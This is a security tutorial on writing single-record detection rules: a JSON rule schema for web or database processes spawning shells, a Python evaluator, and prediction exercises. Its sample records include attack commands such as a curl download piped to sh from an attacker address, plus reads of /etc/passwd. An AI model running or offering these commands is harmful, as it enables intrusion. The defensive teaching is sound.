## Write Your First Rule: Select, Exclude, Explain

### Advance Organizer

**Goal.** You will write a detection rule as a file, state what data it needs, read the code that evaluates it, and predict the result for every record before running it.

**Prerequisites**

- *Finding the Behavior the Attacker Cannot Skip:* pick an action the attacker must perform to reach the goal, not a value they can swap cheaply.
- *A Shared Schema for Unlike Records:* rename fields from different logs so each event has an actor, action, target and time.

**When this procedure applies.** Use it when **one record**, with the right fields, is enough to judge the behavior. It does not cover behaviors you can only see by counting or linking several records.

**Three new terms**

| Term | Plain meaning |
| --- | --- |
| **Declarative rule schema** | A fixed layout for a rule *file*. The file says **what** to match, and separate code decides **how**. |
| **Selection predicate** | A predicate is a yes/no question about one record. This one picks the candidates. |
| **Exclusion predicate** | A yes/no question that removes candidates you have shown to be legitimate. |

> [!question] Entry Prediction  
> A web server was broken into. It ran shell commands and sent data to `203.0.113.50`. A teammate proposes two rules:
>
> - **Rule A:** alert on any connection to `203.0.113.50`.
> - **Rule B:** alert whenever any program starts a shell (a program that runs typed commands).
>
> How does each rule let you down next week?

> [!check]- Answer & Why  
> **Rule A** is a blocklist. It sits low on the Pyramid of Pain: the attacker rents a new address, and the rule goes quiet while the same intrusion technique still works. The same is true of a list of file hashes.
>
> **Rule B** targets a behavior, but too broadly. Administrators, scheduled jobs and install scripts start shells all day. The real alerts drown.
>
> A better question combines the behavior with its context: *did a **web service** start a shell?* Even that will need exclusions.

### Conceptual Why + Worked Example

#### Step 0: Start from the raw records

`auditd` is the Linux audit service. When the web server's PHP program (`php-fpm`) starts a command, auditd writes two records that share serial number `9041` (trimmed here):

```text
type=SYSCALL msg=audit(1794993130.212:9041): arch=c000003e syscall=59 success=yes
  ppid=812 pid=4471 uid=33 euid=33 comm="sh" exe="/usr/bin/dash"
type=EXECVE msg=audit(1794993130.212:9041): argc=3 a0="sh" a1="-c" a2="id"
```

System call 59 is `execve`. User 33 is the web service account. `dash` is the program that `sh` points to on this host. `id` is a command that prints the current user, a common first thing for an intruder to run.

Two other sources recorded activity minutes later:

```text
flow : 09:14:00Z 10.0.1.20 -> 203.0.113.50:443  bytes_out=48210733 bytes_in=9120
cloud: 09:15:30Z ListBuckets  AssumedRole session=i-0a1b2c3d4e5f67890  sourceIP=203.0.113.50
```

The flow record shows about 48 MB leaving, with contents encrypted. The cloud record shows the server's own temporary credential being used from the outside address.

#### Step 1: Normalize into one event per line

A **normalizer** merges the two audit records, decodes any hex-encoded argument (auditd hex-encodes arguments that contain spaces), and writes one JSON object per line:

```json
{"id":"e2","time":"2026-11-18T09:12:10Z","source":"process_exec","action":"exec","parent_exe":"/usr/sbin/php-fpm8.2","exe":"/usr/bin/dash","arg1":"-c","arg2":"id"}
```

| Shared schema part | Fields here |
| --- | --- |
| Actor | `parent_exe` (the program that was running) |
| Action | `action` |
| Target | `exe`, `arg1`, `arg2` |
| Time | `time` |

The raw record has only `ppid=812`, not the parent's path. The normalizer must **look up** process 812, using PID plus start time, to fill `parent_exe`. If the sensor never saw that process, the field is empty. Remember this; it matters in Step 5.

#### Step 2: Name the behavior

The attacker's goal is to run operating system commands through the web application. In this application, that happens when **a web service program starts a shell**.

```mermaid
flowchart TD
    W["php-fpm8.2 (web service)"] --> E1["e1: sh -c make-thumb<br/>normal upload"]
    W --> E2["e2: sh -c id"]
    W --> E3["e3: sh -c make-thumb, then curl piped to sh"]
    E3 --> E4["e4: curl"]
    S["sshd (remote admin login)"] --> E5["e5: bash"]
    U["parent not observed"] --> E8["e8: sh -c cat /etc/passwd"]
```

Notice that e1 is normal. This application really does start a shell to shrink uploaded images.

#### Step 3: Write the rule file

`web_shell.json`:

```json
{
  "title": "Web service process starts a shell",
  "requires": {"source": "process_exec", "fields": ["exe", "parent_exe"]},
  "selection": {
    "parent_exe": {"in": ["/usr/sbin/php-fpm8.2", "/usr/sbin/nginx"]},
    "exe": {"in": ["/usr/bin/dash", "/usr/bin/bash"]}
  },
  "exclusions": [
    {
      "name": "thumbnail_job",
      "reason": "Upload page resizes images through one fixed script",
      "when": {
        "parent_exe": {"equals": "/usr/sbin/php-fpm8.2"},
        "arg1": {"equals": "-c"},
        "arg2": {"fullmatch": "/usr/local/bin/make-thumb /srv/uploads/[0-9a-f]{32}\\.jpg"}
      }
    }
  ]
}
```

| Key | What it does | Why it is there |
| --- | --- | --- |
| `requires` | Names the log source and the fields needed to judge a record | Missing data must not look like "all clear" |
| `selection` | Every condition must be true (AND); `in` accepts any listed value (OR) | Describes the behavior |
| `exclusions` | Inside one block, AND; between blocks, OR | Each block describes one known legitimate activity |
| `reason` | Says why the block exists | A later reader can check whether it is still true |

`fullmatch` uses a **regular expression**, a compact pattern for text. `[0-9a-f]{32}` means exactly 32 characters, each a digit or a letter `a` to `f`. `\\.` means a literal dot. **Full** match means the whole value must fit, with nothing before or after.

The logic is:

$$
\text{ALERT} = \text{selection} \text{ AND NOT } (\text{exclusion}_1 \text{ OR } \text{exclusion}_2 \text{ OR } \dots)
$$

#### Step 4: Read the evaluator

This is your read, parse, keep loop from *From a Blank File*. The change is that the "keep" test now lives in the rule file.

`evaluate.py`:

```python
import json, re, sys

def holds(test, value):
    """One test on one field. A missing field (None) never passes."""
    if value is None:
        return False
    if "equals" in test:
        return value == test["equals"]
    if "in" in test:
        return value in test["in"]
    if "fullmatch" in test:          # the WHOLE value must fit the pattern
        return re.fullmatch(test["fullmatch"], value) is not None
    raise ValueError(f"unknown operator: {test}")

def block(conditions, event):
    """A block is true only if EVERY condition in it is true (AND)."""
    return all(holds(test, event.get(field))
               for field, test in conditions.items())

def evaluate(rule, event):
    need = rule["requires"]
    if event.get("source") != need["source"]:
        return "SKIP"                              # not this rule's kind of record
    missing = [f for f in need["fields"] if event.get(f) is None]
    if missing:
        return "BLIND missing=" + ",".join(missing)  # cannot judge
    if not block(rule["selection"], event):
        return "NO_MATCH"
    for ex in rule["exclusions"]:                  # any ONE exclusion is enough (OR)
        if block(ex["when"], event):
            return "EXCLUDED by=" + ex["name"]
    return "ALERT"

def load(path):
    with open(path) as f:
        rule = json.load(f)
    # Refuse rule files that would go wrong silently.
    assert rule["selection"], "empty selection matches everything"
    assert set(rule["selection"]) <= set(rule["requires"]["fields"]), \
        "a selection field is not declared in requires"
    assert all(ex["when"] for ex in rule["exclusions"]), \
        "an empty exclusion hides everything"
    return rule

if __name__ == "__main__":
    rule = load(sys.argv[1])
    for line in sys.stdin:             # one record at a time, so it works on a live stream
        event = json.loads(line)
        print(event["id"], evaluate(rule, event))
```

Run it with `python3 evaluate.py web_shell.json < events.jsonl`.

This is a small **streaming detection pipeline**: a record arrives, is normalized, is judged, and a verdict leaves. It does not wait for the whole log.

```mermaid
flowchart TD
    R["One record"] --> A{"Right source?"}
    A -- no --> SK["SKIP"]
    A -- yes --> B{"Required fields present?"}
    B -- no --> BL["BLIND"]
    B -- yes --> C{"Selection true?"}
    C -- no --> NM["NO_MATCH"]
    C -- yes --> D{"Any exclusion true?"}
    D -- yes --> EX["EXCLUDED"]
    D -- no --> AL["ALERT"]
```

Why are `arg1` and `arg2` absent from `requires`? Only the exclusion uses them. If they are missing, the exclusion fails and the alert **stands**, which is the safer direction.

#### Step 5: Predict record by record

In the table, `T` means `/usr/local/bin/make-thumb /srv/uploads/<32 hex characters>.jpg`.

| id | source | parent → program | `arg2` or detail | Verdict | Why |
| --- | --- | --- | --- | --- | --- |
| e1 | process_exec | php-fpm → dash | `T` | `EXCLUDED` | Selected, and the whole command fits |
| e2 | process_exec | php-fpm → dash | `id` | `ALERT` | Selected; does not fit |
| e3 | process_exec | php-fpm → dash | `T; curl -s http://203.0.113.50/a | sh` | `ALERT` | Extra text breaks the full match |
| e4 | process_exec | dash → curl | (`arg1` is `-s`) | `NO_MATCH` | Parent and program are not listed |
| e5 | process_exec | sshd → bash | none | `NO_MATCH` | Parent is not a web service |
| e6 | net_flow | none | 48 MB outbound | `SKIP` | Different source |
| e7 | cloud_api | none | `ListBuckets` | `SKIP` | Different source |
| e8 | process_exec | **missing** → dash | `cat /etc/passwd` | `BLIND` | `parent_exe` is unknown |

`SKIP` and `NO_MATCH` do **not** mean harmless. e4, e6 and e7 are all part of the attack. This rule simply does not ask about them.

`BLIND` is a gap statement produced by the machine. Collecting more DNS or flow logs would not help the rule judge e8. It needs the **missing field**, so the fix is in process coverage.

#### Step 6: It fired. Is it finished?

No. Firing on the incident shows only that the rule can catch *this* case. Three more questions remain.

**1. What else does it fire on?** Suppose one week holds these selected records (made-up practice numbers): 4,200 thumbnail jobs, 3 attack shells and 12 other legitimate shells.

| Version | Alerts | True alerts | Precision |
| --- | --- | --- | --- |
| No exclusions | 4,215 | 3 | $3/4215 \approx 0.07\%$ |
| With `thumbnail_job` | 15 | 3 | $3/15 = 20\%$ |

At 0.07%, a person reading alerts soon learns to ignore them. That is **alert fatigue**, and it comes from a low base rate: real attacks are rare among the records selected.

**2. What does the exclusion let through?** A tempting shortcut is "exclude any command containing `make-thumb`". That would hide e3, because the attacker only has to include those words. An exclusion is a door you hold open, so make it exactly as wide as the legitimate activity.

**3. What could it not judge?** Count the `BLIND` results. A rule that is blind to many records can look quiet and healthy.

### Faded Example

Now write a rule for **off-instance credential use**. The server's role session is named after its instance ID (`i-` followed by 17 hex characters). The server's own cloud calls leave through your NAT gateway, a shared outbound address, `198.51.100.7`.

Fill in ①, ② and ③. The evaluator does not change.

```text
{
  "title": "Instance role credential used from outside our network",
  "requires": {"source": "cloud_api", "fields": ["principal_type", ①]},
  "selection": {
    "principal_type": {"equals": "AssumedRole"},
    "session_name": {②}
  },
  "exclusions": [
    {"name": "our_nat", "reason": "Instance calls leave through our NAT",
     "when": {③}}
  ]
}
```

Then predict a verdict for each record.

| id | action | `principal_type` | `session_name` | `source_ip` |
| --- | --- | --- | --- | --- |
| c1 | GetObject | AssumedRole | `i-0a1b2c3d4e5f67890` | `198.51.100.7` |
| c2 | ListBuckets | AssumedRole | `i-0a1b2c3d4e5f67890` | `203.0.113.50` |
| c3 | ListBuckets | AssumedRole | `j.cruz` | `192.0.2.44` |
| c4 | CreateUser (AccessDenied) | AssumedRole | `i-0a1b2c3d4e5f67890` | `203.0.113.50` |
| c5 | GetObject | AssumedRole | `i-0a1b2c3d4e5f67890` | *missing* |
| c6 | GetObject | AssumedRole | *missing* | `203.0.113.50` |

> [!question] Fill the blanks and predict c1 to c6  
> Write down all three blanks and six verdicts before opening the key.

> [!check]- Answer & Why  
> ① `"session_name"`
>
> ② `"fullmatch": "i-[0-9a-f]{17}"`
>
> ③ `"source_ip": {"in": ["198.51.100.7"]}`
>
| id | Verdict | Why |
| --- | --- | --- |
| c1 | `EXCLUDED` | Instance credential, expected address |
| c2 | `ALERT` | Instance credential, outside address |
| c3 | `NO_MATCH` | Session name is a person, not an instance |
| c4 | `ALERT` | A denied call still shows someone outside holds the credential |
| c5 | `ALERT` | `source_ip` is used only by the exclusion, so the exclusion fails |
| c6 | `BLIND` | The selection cannot be judged without `session_name` |
>
> `source_ip` stays out of `requires` on purpose. Adding it would turn c5 from a visible alert into `BLIND`.

### Boundary Conditions & Failure Modes

| Failure | What happens | What to do |
| --- | --- | --- |
| Parent path never observed, or events lost under load | `BLIND`, or no record at all | Count `BLIND`; check sensor coverage separately, since lost events produce no verdict |
| Server upgraded to `php-fpm8.3` | Quiet `NO_MATCH` | Update the list when software changes |
| Web service → Python → shell | Direct parent is Python, so `NO_MATCH` | Use an ancestry walk to fill an ancestor field |
| Attacker runs code inside PHP, or starts a program without a shell | No shell record to select | Cover that behavior with another rule |
| Attacker replaces the `make-thumb` script | The excluded command now runs their code | Watch writes to that file |
| Developers change the thumbnail command | Many alerts appear | Review the change, then update the exclusion |
| Stolen credential used **on** the instance | Leaves through your NAT, so `EXCLUDED` | The cloud rule cannot see this; rely on host evidence |
| Cloud calls use a private network path | Private source address causes false alerts | List those addresses only after confirming they are yours |

The exe path is stronger evidence than `comm`, which a program can set itself. Arguments are also supplied by whoever starts the program, which is why any exclusion that relies on them must be tight.

#### What an alert does not decide

> [!question] Containment rehearsal  
> e2, e3, e6 and e7 are confirmed. A colleague says, "Power off the web server now." What is wrong with that as the **first** step?

> [!check]- Answer & Why  
> Powering off destroys what exists only in memory: running processes and open connections. It also does not stop c2. The attacker already holds a temporary credential and is using it from their own machine.
>
> A better order:
>
> 1. Capture volatile evidence, quickly.
> 2. Isolate the server's network from the cloud side, and confirm that open connections actually drop. Some firewall changes block only new ones.
> 3. In parallel, deny the role's already-issued sessions.
> 4. Then fix the underlying weakness and rebuild.
>
> Steps 2 and 3 are both needed: a host still under attacker control can fetch fresh credentials. If destruction is in progress and you cannot isolate the host, stopping it may come first, and you record the evidence you gave up.

### Exit Check (Unassisted Problem & Transfer)

Close the examples above before you start.

> [!question] Unassisted problem: the database host  
> The database program `/usr/lib/postgresql/16/bin/postgres` should not start shells, with one exception. It archives its change-log files by running `sh -c` with the command `cp pg_wal/NAME /backup/wal/NAME`, where `NAME` is 24 characters from `0-9` and `A-F`. Treat `dash` and `bash` as shells.
>
> Write the full rule file, including `requires`. Then predict d1 to d6, where `N` is a valid 24-character name.
>
| id | parent → program | `arg2` |
| --- | --- | --- |
| d1 | postgres → dash | `cp pg_wal/N /backup/wal/N` |
| d2 | postgres → dash | `id` |
| d3 | postgres → dash | `cp pg_wal/N /backup/wal/N; curl -s http://203.0.113.50/x | sh` |
| d4 | sshd → bash | none |
| d5 | *missing* → dash | `id` |
| d6 | postgres → dash | `cp pg_wal/00000002.history /backup/wal/00000002.history` |
>
> All records with a shell command have `arg1` equal to `-c`.

> [!check]- Answer & Why
>
> 
>
```json
{
  "title": "Database server starts a shell",
  "requires": {"source": "process_exec", "fields": ["exe", "parent_exe"]},
  "selection": {
    "parent_exe": {"equals": "/usr/lib/postgresql/16/bin/postgres"},
    "exe": {"in": ["/usr/bin/dash", "/usr/bin/bash"]}
  },
  "exclusions": [
    {"name": "wal_archive", "reason": "Database copies change-log files to backup",
     "when": {
       "arg1": {"equals": "-c"},
       "arg2": {"fullmatch": "cp pg_wal/[0-9A-F]{24} /backup/wal/[0-9A-F]{24}"}
     }}
  ]
}
```
>
| id | Verdict | Why |
| --- | --- | --- |
| d1 | `EXCLUDED` | Exact archive command |
| d2 | `ALERT` | Unexpected command |
| d3 | `ALERT` | Extra text breaks the full match |
| d4 | `NO_MATCH` | Parent is not the database |
| d5 | `BLIND` | Parent unknown |
| d6 | `ALERT` | The name does not fit the 24-character pattern |
>
> d6 may well be legitimate, because the database also archives history files. The right response is to confirm that, then add a **second narrow pattern** with its reason. Do not widen the first one to "anything starting with `cp`".
>
> This pattern also permits two different names in one command. You could tighten it further so both names must be identical.

> [!question] Transfer: review an egress rule  
> A teammate writes a rule on flow records. It selects connections from web server `10.0.1.20` to port 443, and excludes any Server Name Indication (SNI) that fully matches `.*\.amazonaws\.com` (`.*` means any text). `requires` lists `src_ip` and `dst_port`. They say, "It fired on the incident, so ship it."
>
> Predict f1 to f4, then name the flaw and a repair.
>
| id | `src_ip` | SNI |
| --- | --- | --- |
| f1 | `10.0.1.20` | `acme-uploads.s3.ap-southeast-1.amazonaws.com` (yours) |
| f2 | `10.0.1.20` | `zz-drop.s3.ap-southeast-1.amazonaws.com` (attacker's storage) |
| f3 | `10.0.1.20` | *missing* |
| f4 | `10.0.2.9` | `cdn.example.net` |

> [!check]- Answer & Why  
> Verdicts: f1 `EXCLUDED`, f2 `EXCLUDED`, f3 `ALERT`, f4 `NO_MATCH`.
>
> **Flaw:** f2 is missed. The exclusion trusts a whole cloud provider, where anyone, including an attacker, can create storage. This is trusted-service abuse.
>
> **Repair:** replace the pattern with an exact list of your own names:  
> `"sni": {"in": ["acme-uploads.s3.ap-southeast-1.amazonaws.com"]}`
>
> Keep `sni` out of `requires`, so f3 still alerts.
>
> **Remaining limits:** the client chooses the SNI it sends, so a matching name does not prove where the data went. The repaired rule will also alert on every other legitimate outbound connection on port 443. Measure that before relying on it. A process-level record of which program opened the connection would give a stronger rule.

### Retention Anchors

**Decision triggers**

- A proposed rule names an IP or hash: ask what behavior remains when the value changes.
- A rule fired on the incident: ask what else it fires on, what its exclusions let through, and what it could not judge.
- You want an exclusion: write down the legitimate activity and its evidence first.
- A match arrives: check the evidence and choose containment deliberately.

**Invariants**

- Alert = selection true AND no exclusion true.
- Conditions inside one block are AND; separate exclusion blocks are OR.
- Every selection field is declared in `requires`.
- `BLIND`, `SKIP` and `NO_MATCH` are three different statements, and none means "safe".

**Error traps**

- "Contains" or "ends with any provider name" exclusions that an attacker can satisfy.
- An empty exclusion block, which is true for everything.
- Treating silence as safety when a field or sensor is missing.
- Collecting more log sources while the field the rule needs is still absent.

**One-line model:** declare the data, select the behavior, exclude narrowly with a reason, and predict every record before you run it.
